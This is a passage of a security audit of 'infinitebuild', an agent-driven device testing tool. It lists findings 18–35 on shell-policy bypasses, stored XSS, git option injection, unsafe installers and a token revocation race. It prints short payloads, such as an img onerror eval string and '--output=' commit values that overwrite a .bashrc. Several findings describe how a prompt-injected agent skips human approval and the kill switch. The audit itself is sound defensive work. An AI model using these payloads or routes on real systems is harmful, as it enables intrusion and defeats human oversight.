- Missing control: No step-level check applies the device\_shell group \(admin scope, denied in \`locked\`\) to \`shell\` steps in caller-supplied ticket steps. tokens.py:9 says device shell is admin-only.
- Impact: A control token or a locked-profile agent runs arbitrary shell commands on Android devices. On iOS simulators the same step runs \`sh -c\` on the macOS host \(see the next finding\), which gives host command execution as the user.
- Fix: In look/check/shrink, reject \`shell\` steps \(including those nested in \`repeat\`\) unless policy.denied\('shell', ...\) passes for the current caller scope and policy.
- Second check: confirmed. policy.denied\('ticket\_look', body\) gives 'control' scope when build is false, and checks no step contents. capture\(\) runs run\_step on each step, and the \`shell\` op calls dev.shell\(str\(arg\)\) directly. (`infinitebuild/server.py:416-426; infinitebuild/policy.py:58,212-222; infinitebuild/loop.py:336-341; infinitebuild/testrunner.py:150-151`) Gain: Arbitrary Android device shell commands through \`shell:\` steps. The iOS host-exec claim was not verified.. Blast radius: own.

### 18. Ticket \`source\` makes the server's GitHub CLI read any issue its credentials can reach

medium · confidence high · second check: confirmed · `infinitebuild/loop.py:214` · unit review · F-24ddd403a5

- Attacker: A REST caller with a control-scope token. They control body\['source'\] of POST /api/v1/tickets.
- Path: server.py:389 source -&gt; loop.py:228 \_gh\_issue -&gt; loop.py:209-214 any owner/repo\#N or github URL -&gt; \`gh issue view N --repo owner/repo\` with the server owner's gh auth -&gt; loop.py:229-239 body/title stored -&gt; server.py:394 returned in the response and via GET.
- Missing control: The repository is not limited to the project's own repo or to an allow-list. Only the \`project\` field is checked \(server.py:386\).
- Impact: The caller can read titles, bodies and labels of private issues in any repository that the server's GitHub account can access.
- Fix: Accept only issues of the configured project's repository \(or an allow-list\), or ignore \`source\` for REST callers below admin.
- Second check: confirmed. \_gh\_issue accepts any owner/repo\#N or github.com issue URL and runs \`gh issue view N --repo owner/repo\` with the server's credentials. There is no allow-list, and the server checks only \`project\`. (`infinitebuild/loop.py:208-230; infinitebuild/server.py:386-394`) Gain: Title, body and labels of any issue in any repository the server's gh credentials can read, including private repos unrelated to the project. The data is returned in the response and stored on the ticket.. Blast radius: other-users.

### 19. Required human approval for real devices is skipped when the phone is named by serial, label, 'physical' or 'usb'

medium · confidence high · second check: confirmed · `infinitebuild/policy.py:270` · unit review · F-57a9ccbbd1

- Attacker: A prompt-injected or rogue agent calling a device tool. It controls the device selector argument, for example device='R58M123ABC', 'my physical phone' or 'usb tablet'.
- Path: The agent calls a tool with device=&lt;real serial&gt; \(the serial is listed by the observe-scope tool fleet\_status, mcp\_server.py:125\). guard -&gt; needs\_approval \(policy.py:574\) looks only for the substring 'real' in on/devices/serial/device \(policy.py:270\), so no approval is requested. fleet.devices then still selects the real phone, because it was named by serial or label or the request said 'physical'/'usb' \(fleet.py:101-103\). Also, when 'host' is in require\_approval, a BUILDS tool returns early at policy.py:266-268 before the real-device check runs.
- Missing control: The approval decision for the real\_devices group is made on a text heuristic of the arguments rather than on the resolved device set, and it ignores the serial, label, 'physical' and 'usb' selectors that fleet.devices accepts.
- Impact: With \`require\_approval: \[real\_devices\]\` set, the agent drives, installs to, or reads the screen of a real phone that someone is testing by hand, and no person approves it.
- Fix: Decide about real devices after resolving the selector: have fleet.devices \(or guard\) call realdev.real\_serials on the chosen devices and require approval when any of them is real, and remove the early return at policy.py:266-268.
- Second check: confirmed. needs\_approval checks only the substring 'real' in on/devices/serial/device \(policy.py:270\) and returns early for BUILDS \(policy.py:266-268\). fleet.devices still returns a real phone when it is named by serial or label, or when the spec says 'physical' or 'usb' \(fleet.py:101-103\). (`infinitebuild/policy.py:260-271; infinitebuild/fleet.py:93-103`) Gain: It drives, installs to or reads a real phone with no approval prompt, by naming it by serial \(listed by fleet\_status\), by label, or with 'physical'/'usb'. A BUILDS tool also returns early when 'host' is also in require\_approval.. Blast radius: other-users.

### 20. Virtual printer renders attacker ESC/POS with no size bound: a \~1 KB print job makes the dashboard allocate tens of GB and blocks its event loop

medium · confidence high · second check: confirmed · `infinitebuild/printer.py:195` · unit review · F-96cba7c64f

- Attacker: The app or web page under test. It can reach the printer port \(10.0.2.2:9100 or localhost:9100, or the Docker bridge address\), or it can write InfiniteBuildPrint lines to logcat. It controls the ESC/POS bytes.
- Path: TCP bytes -&gt; PrinterServer.\_handle reads them \(printer.py:470\) and passes them to Parser.feed \(printer.py:473\). Each 3-byte \`ESC d 0xFF\` adds a 7650-row feed block \(printer.py:195\), and \`GS \!\` scales text up to 8x8 \(printer.py:220, resized at printer.py:338\). \`\_store\` calls \`save\` and then \`render\` \(printer.py:486, 409\) with no limit on the block count or the image height. render keeps every block image and then builds \`paper\` plus two RGB copies \(printer.py:323, 386, 392\). The Bluetooth path does the same: watch\_bluetooth \(pos\_hw.py:110\) -&gt; collect\_bluetooth\_prints -&gt; assemble any number of base64 parts of any size \(pos\_hw.py:65-80\) -&gt; Parser -&gt; save \(pos\_hw.py:96-100\). The dashboard starts both \(dashboard.py:670-680\).
- Missing control: Nothing bounds the parser buffer \(\`self.buf += data\` waits for up to 4 GB on \`GS v 0\`, printer.py:114, 272\), the number of blocks, the total feed or paper height, the text width x magnification, or the decoded Bluetooth job size. Rendering also runs synchronously on the dashboard's event loop.
- Impact: About 1 KB of \`ESC d\` commands produces more than 10 GB of PIL allocations in the dashboard process. That kills or stalls the dashboard and the printer, and can push the host into OOM. The trigger repeats each time the Bluetooth watcher re-reads logcat.
- Fix: Cap the parser buffer and each job's size, cap the block count and the total rendered height \(for example 20,000 px\) and the width x magnification, reject a Bluetooth job above a byte limit, and run render in a worker thread with those caps.
- Second check: confirmed. Parser.feed appends a \('feed', v\*30\) block for each ESC d with no count limit. render\(\) calls Image.new for each block and for the full paper height with no limit, and \_store calls save/render inline in the asyncio handler. Image.new is not limited by MAX\_IMAGE\_PIXELS. One part of the stated impact is overstated: \_SEEN stops the same Bluetooth job from being re-parsed until the process restarts. (`infinitebuild/printer.py:192-195, 321-323, 385-393, 473-474, 483-486; infinitebuild/pos_hw.py:89-100`) Gain: A job of about 1 KB of repeated \`ESC d 0xFF\` adds 7650-row feed blocks with no limit. render\(\) then builds every block, a paper image and two RGB copies with no bound on height. This runs synchronously on the dashboard event loop, so it can use many GB of memory and stall or OOM-kill the dashboard and printer.. Blast radius: none.

### 21. \`shell\` test step runs device shell with no device\_shell policy or admin-scope check

medium · confidence high · second check: confirmed · `infinitebuild/testrunner.py:151` · unit review · F-69f57c97b1

- Attacker: A control-scope token holder \(REST look/check steps or a \`tests\` directory\), or a prompt-injected agent that calls ticket\_look under the \`locked\` profile.
- Path: REST body.steps -&gt; server.py:416 policy.denied\('ticket\_look', ...\) checks only the tool name and the build arg \(policy.py:212-222, 358-363\) -&gt; loop.capture:341 -&gt; testrunner.run\_step op 'shell' -&gt; dev.shell\(str\(arg\)\) \(testrunner.py:150-151\) -&gt; Device.shell runs adb shell with no check \(device.py:103-104\).
- Missing control: The MCP \`shell\` tool is in the device\_shell group \(policy.py:48\), needs admin scope and is denied in \`locked\`. The \`shell\` step reaches the same effect and never consults policy or CALLER\_SCOPE.
- Impact: A control token or an agent under the \`locked\` profile gets arbitrary device shell, which tokens.py:9 reserves for admin and the locked profile is meant to block.
- Fix: In run\_step, refuse the \`shell\` op \(and the shell-type conditions\) when policy.denied\('shell'\) returns a reason under the current CALLER\_SCOPE and profile.
- Second check: confirmed. server.act calls policy.denied\('ticket\_look', body\). tool\_scope gives 'control' for ticket\_look when build is false, and groups\_of\('ticket\_look'\) is empty, so neither the scope check nor the locked deny on device\_shell applies. The steps then reach run\_step, where op 'shell' calls dev.shell\(arg\) with no check. (`infinitebuild/server.py:416-427; infinitebuild/policy.py:42-49, 212-222, 351-363; infinitebuild/loop.py:336-341; infinitebuild/testrunner.py:150-151; infinitebuild/device.py:103-104`) Gain: Arbitrary \`adb shell\` on the leased emulators \(rooted per the threat model\) through a \`{shell: ...}\` step. On web devices the same step runs arbitrary page JavaScript. Control scope and the locked profile are meant to withhold this.. Blast radius: other-users.

### 22. tokens.check rewrites tokens.json on every request, which can bring back a revoked token

medium · confidence high · second check: confirmed · `infinitebuild/tokens.py:116` · unit review · F-9faba07e04

- Attacker: Holder of a leaked token who keeps sending authenticated requests while the owner runs \`infinitebuild token revoke\`.
- Path: Each authenticated request runs tokens.check -&gt; \_load\(\) \(tokens.py:104\) -&gt; sets last\_used -&gt; \_save\(d\) with the snapshot taken earlier \(tokens.py:114-116\); meanwhile the CLI revoke\(\) in another process does \_load/del/\_save \(tokens.py:79-84\) with no lock between them.
- Missing control: The read-modify-write of tokens.json has no file lock and no re-read, so a stale snapshot overwrites a revocation \(or a token created at the same time\).
- Impact: A revoked token is silently restored and keeps admin/control access, which breaks the 'instant revocation' defence. The attacker can widen the window by sending requests continuously.
- Fix: Use plat.file\_lock around every load-modify-save of tokens.json and re-read inside the lock \(or store last\_used in a separate file and never rewrite the hash table from check\(\)\).
- Second check: confirmed. check\(\) runs \_load, mutates the dict and \_saves the whole dict back. revoke\(\) in another process runs \_load, del, \_save. Neither uses a lock or re-reads the file, so a stale snapshot can overwrite the deletion. (`infinitebuild/tokens.py:79-84, 103-118; infinitebuild/server.py:308`) Gain: check\(\) writes back a snapshot of tokens.json that it read before revoke\(\) ran in another process. That restores the deleted entry, so the revoked token works again and stays in the file. A holder who floods authenticated requests makes it likely that a check is between its load and save at the moment of revocation.. Blast radius: other-users.

### 23. Updater treats a failed build-provenance check as a warning, so the release attacker is stopped only by a checksum from the same release

medium · confidence high · second check: confirmed · `infinitebuild/updater.py:127` · unit review · F-28d42c81a9

- Attacker: Someone who can change the release assets \(compromised GitHub account or token, or a modified mirror\); they control both infinitebuild-&lt;v&gt;.tar.gz and SHA256SUMS.
- Path: apply\(\) -&gt; latest\_release\(\) reads tarball and SHA256SUMS URLs from the same release \(updater.py:92-97\) -&gt; verify\(\) compares against the SHA256SUMS fetched from that release \(updater.py:107-117\) -&gt; gh attestation verify fails \(updater.py:121\) -&gt; only logs when INFINITEBUILD\_REQUIRE\_PROVENANCE is unset \(updater.py:125-128\) -&gt; \_fetch extracts and \_pip\_install / \_rebuild\_app run the code \(updater.py:208-216\).
- Missing control: Provenance is not enforced by default when gh is available, and the gh call does not pin the signer workflow \(no --signer-workflow\). Without gh, there is no trust anchor that is independent of the release.
- Impact: A tampered release passes the checksum and installs, which gives code execution as every user who clicks Update. The documented attestation defence gives no protection by default.
- Fix: Fail closed when gh is present and attestation fails \(make REQUIRE\_PROVENANCE the default\), add --signer-workflow for the release workflow, and refuse the update when provenance cannot be checked unless the user opts out explicitly.
- Second check: confirmed. verify\(\) takes the expected hash from the same release's SHA256SUMS and falls through to return 'verified \(checksum\)' when attestation fails. The threat model claims provenance as a defence against this attacker. (`infinitebuild/updater.py:92-97, 110-128, 208-216`) Gain: When the attacker can replace assets but cannot get the workflow to attest their build, a tampered tarball with a matching SHA256SUMS still installs and runs. A failed \`gh attestation verify\` only logs a message unless INFINITEBUILD\_REQUIRE\_PROVENANCE=1. The call also does not pin a signer workflow.. Blast radius: other-users.

### 24. Web devices are created with ignore\_https\_errors=True, so test traffic can be intercepted on the network

medium · confidence high · second check: confirmed · `infinitebuild/web.py:291` · unit review · F-38ab13bb95

- Attacker: Someone on the same Wi-Fi or office network as the InfiniteBuild host; they can answer the TLS connections of the web devices.
- Path: WebFleet.up -&gt; browser.new\_context\(..., ignore\_https\_errors=True\) \(web.py:291\) -&gt; every page and XHR of the web device accepts any certificate -&gt; test steps type resolved test-account secrets \(testrunner.py:282 resolve\_secrets -&gt; web.py:166 type\_text\) into the intercepted site.
- Missing control: Certificate validation is turned off for all web devices, with no opt-in and no documentation of this choice.
- Impact: The network attacker gets test-account passwords and session tokens, and can inject content that the agent then reads \(prompt injection\).
- Fix: Default ignore\_https\_errors to False and enable it only per test or by an explicit setting for staging hosts with private certificates.
- Second check: confirmed. new\_context\(..., ignore\_https\_errors=True\) is set for every web device. \_route only mocks or continues requests, so nothing else validates the certificates. (`infinitebuild/web.py:76-91, 291`) Gain: Every web-device context accepts any certificate, so the attacker can read test-account credentials and tokens typed into pages and inject content that the agent reads.. Blast radius: other-users.

### 25. Installers keep going when the build-provenance check fails, so a release changed through a compromised account still installs

medium · confidence high · second check: confirmed · `install.sh:53` · unit review · F-d65727f0af

- Attacker: Someone who can change the assets of a GitHub release \(for example through a compromised maintainer account or token\). The threat model lists this attacker by name. They upload a modified infinitebuild-&lt;v&gt;.tar.gz and a matching SHA256SUMS to the same release.
- Path: The release JSON is fetched \(install.sh:27-29\) -&gt; the tarball and SHA256SUMS URLs come from the same release \(install.sh:35\) -&gt; the expected hash is read from that release's own SHA256SUMS \(install.sh:46\), so it matches the attacker's tarball \(install.sh:48\) -&gt; \`gh attestation verify\` fails, but the script only prints 'provenance not verified' \(install.sh:52-53\) -&gt; the archive is extracted and its start\_mac.sh runs \(install.sh:56-65\). install.ps1 does the same: at install.ps1:41-42 a non-zero $LASTEXITCODE is ignored, then scripts\\start\_windows.ps1 runs at install.ps1:61.
- Missing control: A failed attestation does not stop the install, even when gh is installed. The scripts also do not honour INFINITEBUILD\_REQUIRE\_PROVENANCE, the option the sibling updater offers \(infinitebuild/updater.py:125\). Because SHA256SUMS comes from the same release as the tarball, the checksum adds nothing against this attacker.
- Impact: A tampered release runs with the user's permissions on every new install or re-install, which defeats the defence the threat model claims for this attacker.
- Fix: When gh is present and \`gh attestation verify\` fails, exit non-zero in install.sh and throw in install.ps1. At minimum, honour INFINITEBUILD\_REQUIRE\_PROVENANCE=1 as updater.py does, and make it the default when gh is available.
- Second check: confirmed. install.sh only echoes 'provenance not verified' when the attestation fails, and install.ps1 ignores a non-zero $LASTEXITCODE. Both take the expected hash from the same release. (`install.sh:46-53, 65; install.ps1:34-42, 61`) Gain: A tampered tarball with a matching SHA256SUMS installs and its scripts/start\_mac.sh or start\_windows.ps1 runs, even when gh is installed and attestation fails. INFINITEBUILD\_REQUIRE\_PROVENANCE is not honoured.. Blast radius: other-users.

### 26. Stored XSS in /tickets: status, confidence and attempts are rendered without escaping

medium · conditional · confidence medium · second check: confirmed · `infinitebuild/dashboard.py:637` · unit review · F-2790f53227

- **Holds if:** The dashboard is run with a cwd or INFINITEBUILD\_PROJECT that contains ticket files written by someone other than the operator.
- Attacker: An author of a ticket.json committed under &lt;project&gt;/.infinitebuild/tickets/&lt;id&gt;/ in a repository from which the dashboard is run \(for example another contributor on a shared team server\). They control 'status', 'attempts' and checks\[-1\].confidence.
- Path: loop.folder\(\) imports a committed ticket.json as a whole into the index \(loop.py:103-109\). This import can be triggered by a cross-site navigation to /tickets/&lt;id&gt;/report, which websec.py:22-23 allows -&gt; tickets\_page reads loop.get\(\) \(dashboard.py:631\) -&gt; cls from t\['status'\] goes into class='s {cls}' unescaped \(637, 641\), confidence goes into the link text unescaped \(636\), and attempts unescaped \(642\) -&gt; CSP allows script-src 'unsafe-inline' \(websec.py:74\).
- Missing control: html.escape is missing on cls, confidence and attempts, while sibling fields in the same row are escaped.
- Impact: Script runs in the dashboard origin. It can drive devices, approve the agent's pending actions \(same-origin Origin\), read /api/flows, and exfiltrate over WebSocket \(connect-src ws: wss: allows any host\).
- Fix: Escape every interpolated value with html.escape\(str\(...\), quote=True\), and render numeric fields through int\(\)/float\(\).
- Second check: confirmed. tickets\_page puts cls \(from t\['status'\].split\(\)\[0\], which can be a payload with no spaces such as \`x'&gt;&lt;img/src=x/onerror=...&gt;\`\), confidence and attempts into the HTML without html.escape. loop.folder\(\) imports a committed ticket.json as it is, and the CSP allows 'unsafe-inline' scripts. (`infinitebuild/dashboard.py:634-642; infinitebuild/loop.py:102-109; infinitebuild/websec.py:22-23, 57-60, 74`) Gain: Stored script in the dashboard origin when the operator opens /tickets. That script can drive devices, approve pending agent actions \(Origin is same-origin\) and read /api/flows.. Blast radius: other-users.

### 27. Git option injection through commit values in the repository-stored test history

medium · confidence medium · second check: confirmed · `infinitebuild/history.py:100` · unit review · F-817bdaa94e

- Attacker: Whoever can write &lt;tests&gt;/.infinitebuild-history.jsonl in the project under test \(a repository author or contributor; the file is meant to be committed, history.py:4-5\). The agent only needs to call test\_history, which is read-only and allowed in the locked profile.
- Path: jsonl row 'commit' \(history.py:57 json.loads, no format check\) -&gt; history.py:75 rows -&gt; history.py:100 \_git\(folder, "log", "--oneline", f"{good\['commit'\]}..{bad\['commit'\]}"\) with good.commit='--output=./' and bad.commit='/../../target' -&gt; git log --output writes the log, including commit subjects the attacker wrote, to the chosen path \(git treating this as an option is the inferred step\). history.py:103 git diff is affected the same way.
- Missing control: Commit values are not checked to be hex SHAs, and there is no \`--end-of-options\` before the revision arguments.
- Impact: Files on the host can be created or overwritten with partly attacker-controlled lines \(for example a shell rc file or InfiniteBuild state\), without a build, in profiles that otherwise block running the repository's code.
- Fix: Skip rows whose commit does not match re.fullmatch\(r"\[0-9a-f\]{7,40}"\), and pass "--end-of-options" before the revision arguments to git log and git diff.
- Second check: confirmed. The commit strings flow from json.loads \(history.py:57\) straight into git argv. There is no SHA format check and no --end-of-options. test\_history is in READ\_ONLY \(policy.py:53\), so the locked profile allows it, and the relative \`tests\` path is skipped by the projects check \(policy.py:374-375\). (`infinitebuild/history.py:55-62, 75, 99-100; infinitebuild/mcp_server.py:1016-1021; infinitebuild/policy.py:50-56`) Gain: In the locked profile, the read-only, observe-scope tool test\_history runs \`git log --oneline "&lt;good&gt;..&lt;bad&gt;"\` \(history.py:100\) with commit values taken from the jsonl without any check. A good commit of \`--output=/tmp/\` and a bad commit of \`/../home/u/.bashrc\` make git parse the joined argument as its --output diff option. git then truncates and writes that path with the one-line log of HEAD, whose commit subjects the author controls. Result: an arbitrary file overwrite with partly attacker-controlled lines, for example a shell rc file, which leads to code execution later. Because stdout is t. Blast radius: other-users.

### 28. iOS device shell runs on the macOS host but is classed as device shell, not a host command

medium · conditional · confidence medium · second check: confirmed · `infinitebuild/ios.py:280` · unit review · F-0e5116fac9

- **Holds if:** This holds if \`simctl spawn\` processes can read and write host paths outside the simulator data folder, which is the usual CoreSimulator behaviour on macOS \(the inferred step\).
- Attacker: Any caller allowed device shell \(the \`shell\` tool, or \`shell\` test steps\) when the policy denies or requires approval for \`host\`. Examples: \`deny: \[host\]\`, \`require\_approval: \[host\]\`, or the ticket-step path above.
- Path: caller command -&gt; ios.py:278-280 IOSDevice.shell -&gt; \`xcrun simctl spawn &lt;udid&gt; sh -c &lt;cmd&gt;\` -&gt; the process runs natively on the Mac as the user, with the host filesystem and network -&gt; policy.py:48 groups \`shell\` only as device\_shell.
- Missing control: iOS shell is not treated as a host command \(group \`host\`\) and is not refused. The docstring calls it 'INSIDE the simulator's environment', but simulator processes are not isolated from the host.
- Impact: A device-shell grant becomes host command and file access, for example writing to \~/Library/LaunchAgents or reading credentials. This happens where the policy meant to block or ask before host commands.
- Fix: Raise AdbError in IOSDevice.shell, or route it through the \`host\` policy group \(and admin scope\) before spawning.
- Second check: confirmed. The only control is the group mapping. \`shell\` is device\_shell only, and nothing in ios.py refuses or reclassifies it. The docstring's claim that commands run 'INSIDE the simulator's environment' is not a control. (`infinitebuild/ios.py:278-280; infinitebuild/policy.py:42-49, 357-363`) Gain: On an iOS simulator, IOSDevice.shell runs \`xcrun simctl spawn &lt;udid&gt; sh -c &lt;cmd&gt;\` \(ios.py:280\). That is a process on the Mac running as the user, which can reach host files and the network. The policy classes it only as device\_shell \(policy.py:48\), so a configuration that blocks or gates \`host\` does not cover it.. Blast radius: own.

### 29. File-writing tools take arbitrary host output paths at control scope, outside the projects confinement

medium · confidence medium · second check: confirmed · `infinitebuild/mcp_server.py:251` · unit review · F-1efb1b3ef9

- Attacker: A remote MCP-over-HTTP client with a 'control' token, or a prompt-injected agent.
- Path: record\_video\(out\_path='/home/u/.infinitebuild/audit.log' or tokens.json\) -&gt; mcp\_server.py:251-253 mkdir parents and dev.record\(seconds, path\) writes the recording to that path \(the write inside device.record is the inferred step\). Also export\_maestro\(out=...\) -&gt; mcp\_server.py:1262-1265 -&gt; maestro.py:97-98 mkdir and maestro.py:110 write '&lt;out&gt;/&lt;name&gt;.yaml' into any directory. policy.denied \(policy.py:369-377\) checks only the keys project/project\_dir/path/tests/folder, so out\_path/out pass even when 'projects:' is configured.
- Missing control: Output paths are not confined to InfiniteBuild's output folders \(recordings/, maestro/\), and absolute paths and '..' are not rejected. The scope is 'control', not admin.
- Impact: The caller can overwrite or create files anywhere the user can write. Examples: replace audit.log \(destroys the audit trail\), tokens.json \(revokes every scoped token\) or YAML/config files in other projects, beyond 'drive devices, run tests'.
- Fix: Resolve out\_path and out under fixed roots relative to the working directory \(recordings/, maestro/\), refuse absolute paths and '..', and add these argument names to the policy projects check.
- Second check: confirmed. out\_path is used as given \(mcp\_server.py:251-253\), and Device.record pulls straight to it. The projects check in denied\(\) never inspects out\_path or out \(policy.py:369-377\). The MP4 content is mostly not attacker-chosen, which limits this to clobbering files and to denial of service on tokens and the audit log. (`infinitebuild/mcp_server.py:247-253, 1261-1265; infinitebuild/device.py:498-503; infinitebuild/policy.py:369-377`) Gain: record\_video \(control scope: it is not in READ\_ONLY or any group\) does mkdir of the parents of an arbitrary out\_path, then \`adb pull\` of the MP4 to that path \(device.py:498-503\). That overwrites any file the user can write, for example \~/.infinitebuild/tokens.json \(all scoped tokens then fail to parse\) or audit.log \(the hash chain breaks\). export\_maestro\(out=...\) likewise writes YAML into any folder. The policy check only looks at the keys project/project\_dir/path/tests/folder.. Blast radius: other-users.

### 30. \`projects:\` folder confinement checks only absolute paths in five argument names; relative paths and other path arguments pass

medium · confidence medium · second check: confirmed · `infinitebuild/policy.py:374` · unit review · F-390797513a

- Attacker: A prompt-injected agent with control or admin scope calling MCP tools. It controls project/path arguments such as project='../other-repo', project\_dir='../x', or out\_path/apk paths.
- Path: The agent calls test\(project='../secret-repo'\) or verify\(project\_dir='../x'\) \(mcp\_server.py:700, 795\). guard -&gt; denied \(policy.py:369-377\) skips the value because it is not absolute \(\`continue\` at policy.py:374-375\). Path arguments under names outside \('project','project\_dir','path','tests','folder'\), such as out\_path \(mcp\_server.py:248\), are never checked. The tool then resolves the path \(easy.project\_root, mcp\_server.py:807\) and builds or reads it. Inferred step: the tool and devloop do not call policy.check\_project themselves.
- Missing control: Relative paths are not resolved against the working directory and checked against pol\['projects'\], and path arguments are checked only by a fixed list of key names.
- Impact: The agent reads, builds \(running that repository's Gradle or npm scripts\) or writes files outside the folders that the managed or user policy allows.
- Fix: Resolve every path-like argument \(relative ones against os.getcwd\(\)\) and check it with \_inside, or call policy.check\_project on the resolved path inside each tool that opens a project or writes a file.
- Second check: confirmed. denied\(\) skips relative paths and checks only five key names, and neither easy.project\_root nor devloop.app\_update calls policy.check\_project. (`infinitebuild/policy.py:369-377; infinitebuild/easy.py:179-186; infinitebuild/devloop.py:300-330; infinitebuild/mcp_server.py:794-843`) Gain: A relative value such as '../other-repo' passes denied\(\), because of the \`continue\` at policy.py:374-375. A value without '/', such as '..', is skipped entirely. Arguments named out\_path, out or apk are never checked. test\(\) resolves the value with easy.project\_root \(easy.py:179-186\), and app\_update/detect/build\_apk \(devloop.py:300-337\) build and read it, with no check\_project anywhere on that path. So the agent can read or build repositories outside the allowed folders.. Blast radius: own.

### 31. Ticket artifact endpoint reads whatever path ticket.json names

medium · conditional · confidence medium · second check: confirmed · `infinitebuild/server.py:463` · unit review · F-976a3541f6

- **Holds if:** A ticket.json committed in or written to the app repository checked out as the server's project or working directory can be controlled by someone other than the operator.
- Attacker: Observe-scope token holder, together with whoever can put a ticket.json in the project tree that the server loads \(a contributor whose branch is checked out on a CI server\).
- Path: GET /api/v1/tickets/{id}/report \(observe\) -&gt; loop.get loads ticket.json, including from &lt;INFINITEBUILD\_PROJECT or cwd&gt;/.infinitebuild/tickets/&lt;id&gt;/ticket.json \(loop.py:103-108\) -&gt; p = Path\(checks\[-1\]\[key\]\) \(server.py:461\) -&gt; p.read\_bytes\(\) returned \(server.py:463\).
- Missing control: Nothing checks that the artifact path is inside the ticket's folder.
- Impact: Arbitrary file read on the server, for example \~/.infinitebuild/server\_token, which turns observe access into admin.
- Fix: Resolve the path and require it to be inside Path\(t\['folder'\]\) \(or build it from the folder and a fixed file name\).
- Second check: confirmed. GET routes need only observe scope \(tokens.py:124-125\), and the artifact handler reads whatever path the ticket JSON names. (`infinitebuild/server.py:452-463; infinitebuild/loop.py:102-109; infinitebuild/tokens.py:122-125`) Gain: loop.folder\(\) loads a committed ticket.json for any well-formed ID that is not in the index \(loop.py:102-109\). The artifact endpoint then calls read\_bytes\(\) on checks\[-1\]\[key\] \(server.py:461-463\) with no containment check. That gives an arbitrary file read, for example \~/.infinitebuild/server\_token, which is the legacy admin token \(tokens.py:101-102\).. Blast radius: other-users.

### 32. Webhook treats any \`labeled\` event as maintainer-trusted, whoever sent it and whichever label

medium · conditional · confidence medium · second check: confirmed · `infinitebuild/server.py:505` · unit review · F-5df31543e1

- **Holds if:** The app repository's issue forms or automation apply the trigger label at creation, or the operator sets INFINITEBUILD\_LABEL to a label they apply \(or to empty\).
- Attacker: A stranger who opens an issue in the app repository.
- Path: GitHub delivery issues.labeled -&gt; trusted = author\_association in TRUSTED\_AUTHORS or action == 'labeled' \(server.py:505\) -&gt; label filter only checks that \`want\` is somewhere in the issue's labels \(server.py:508-510\) -&gt; loop.open\_ticket + autopilot\(t\) with the stranger's title/body \(server.py:514-518\). Inferred step: GitHub emits \`labeled\` events, sent by the author, for labels that an issue form applies at creation.
- Missing control: Nothing checks data\['sender'\] \(its permission or association\) or that data\['label'\]\['name'\] is the trigger label. An empty INFINITEBUILD\_LABEL removes the label filter entirely.
- Impact: An untrusted outsider's issue text starts the autopilot agent with no maintainer action, which defeats the 'only once a maintainer labels them' rule.
- Fix: For action 'labeled', require data\['label'\]\['name'\] == want and check the sender's association or permission \(for example via the collaborators API\), and refuse an empty trigger label.
- Second check: confirmed. Neither data\['sender'\] nor data\['label'\]\['name'\] is checked. The action name alone grants trust. (`infinitebuild/server.py:499-518`) Gain: Any \`labeled\` action sets trusted=True whoever sent it \(server.py:505\). The label check only asks whether the trigger label is somewhere on the issue \(server.py:508-510\), and an empty INFINITEBUILD\_LABEL disables it. If GitHub emits \`labeled\` for labels that an issue template applies at creation, a stranger's issue starts the autopilot with no maintainer action.. Blast radius: other-users.

### 33. Share page renders the device label with innerHTML \(stored XSS on the dashboard origin\)

medium · confidence medium · second check: confirmed · `infinitebuild/share.py:171` · unit review · F-33247cebf3

- Attacker: Any principal that can set a device label \(labels are 'shared by the dashboard, the CLI and Claude', labels.py:1-2\), for example a prompt-injected agent; the label is up to 80 chars.
- Path: labels.set\_label stores the name unescaped \(labels.py:23-31\) -&gt; /s/{token}/devices returns it as v.label \(inferred, dashboard.py\) -&gt; SHARE\_HTML sets t.querySelector\('b'\).innerHTML=\(v.label\|\|v.kind\)+... \(share.py:171\); the CSP allows script-src 'unsafe-inline' \(websec.py:74\), so an inline handler such as &lt;img src=x onerror=...&gt; runs.
- Missing control: No textContent or escaping for the label; the sibling line 171 uses textContent for kind.
- Impact: A label like &lt;img src=x onerror=eval\(location.hash.slice\(1\)\)&gt; runs script on http:​//localhost:8787 when the local share link is opened. Same-origin requests then pass the Origin checks and drive dashboard actions outside the agent's policy and scope limits.
- Fix: Build the label with textContent \(append the LIVE badge as a separate element\), and drop 'unsafe-inline' from script-src where possible.
- Second check: confirmed. Labels are stored unescaped \(labels.py:23-31\) and rendered with innerHTML, and the CSP does not block inline event handlers. (`infinitebuild/share.py:171; infinitebuild/dashboard.py:343-357, 549-576; infinitebuild/websec.py:72-75; infinitebuild/labels.py:23-31`) Gain: share\_devices returns the raw label \(dashboard.py:356\), and SHARE\_HTML assigns it to innerHTML \(share.py:171\). The CSP allows 'unsafe-inline' scripts \(websec.py:74\), so an 80-character payload such as an img onerror handler runs on the dashboard origin when the share link is opened on localhost. Same-origin fetches then pass the Origin check, for example POST /api/approvals/&lt;id&gt;/approve or /api/unfreeze. This gives stored XSS that lets an agent get past human approval and the kill switch.. Blast radius: other-users.

### 34. Keychain secret passed on the command line of \`security\`

low · confidence high · second check: confirmed · `infinitebuild/accounts.py:48` · unit review · F-d99bb6da11

- Attacker: Another local account on the same macOS host that lists processes \(ps\) while a value is being saved
- Path: infinitebuild account set / migrate\_to\_keychain / dlp.make\_canaries -&gt; set\_value -&gt; \_kc\_set runs \`security add-generic-password ... -w &lt;value&gt;\` \(accounts.py:48-49\), which puts the value in argv
- Missing control: The secret is not passed through stdin \(for example, \`-w\` given last without a value so that \`security\` prompts, or through \`security -i\`\).
- Impact: A test-account password, PIN or canary value becomes visible to other local users for the short time the process runs.
- Fix: Pass the password through stdin, for example with \`security -i\` and a command written to stdin, instead of as an argv element.
- Already tracked in the repository: Comment at accounts.py:47 notes that the value goes through argv.
- Second check: confirmed. \_kc\_set passes the secret as an argv element. The comment at accounts.py:47 admits that it goes through argv. (`infinitebuild/accounts.py:45-50`) Gain: While \`security add-generic-password ... -w &lt;value&gt;\` runs, the test-account value is visible in that process's argv.. Blast radius: other-users.

### 35. Share-link WebSocket has no message size limit \(max\_msg\_size=0\)

low · confidence high · second check: confirmed · `infinitebuild/dashboard.py:388` · unit review · F-6d8af22165

- Attacker: Anyone given a read-only share link \(reachable through the internet tunnel\).
- Path: /s/{token}/ws/{serial} \(dashboard.py:593\) -&gt; share\_ws -&gt; stream\_ws creates WebSocketResponse\(max\_msg\_size=0\) \(388\) -&gt; \`async for \_ in ws\` \(412\) reads and buffers whatever the client sends, with no limit.
- Missing control: There is no message size limit, although the client is never expected to send anything.
- Impact: A share-link viewer can exhaust the host's memory and stop the dashboard and fleet control.
- Fix: Set a small max\_msg\_size \(for example 4 KiB\) and close the socket on any client message.
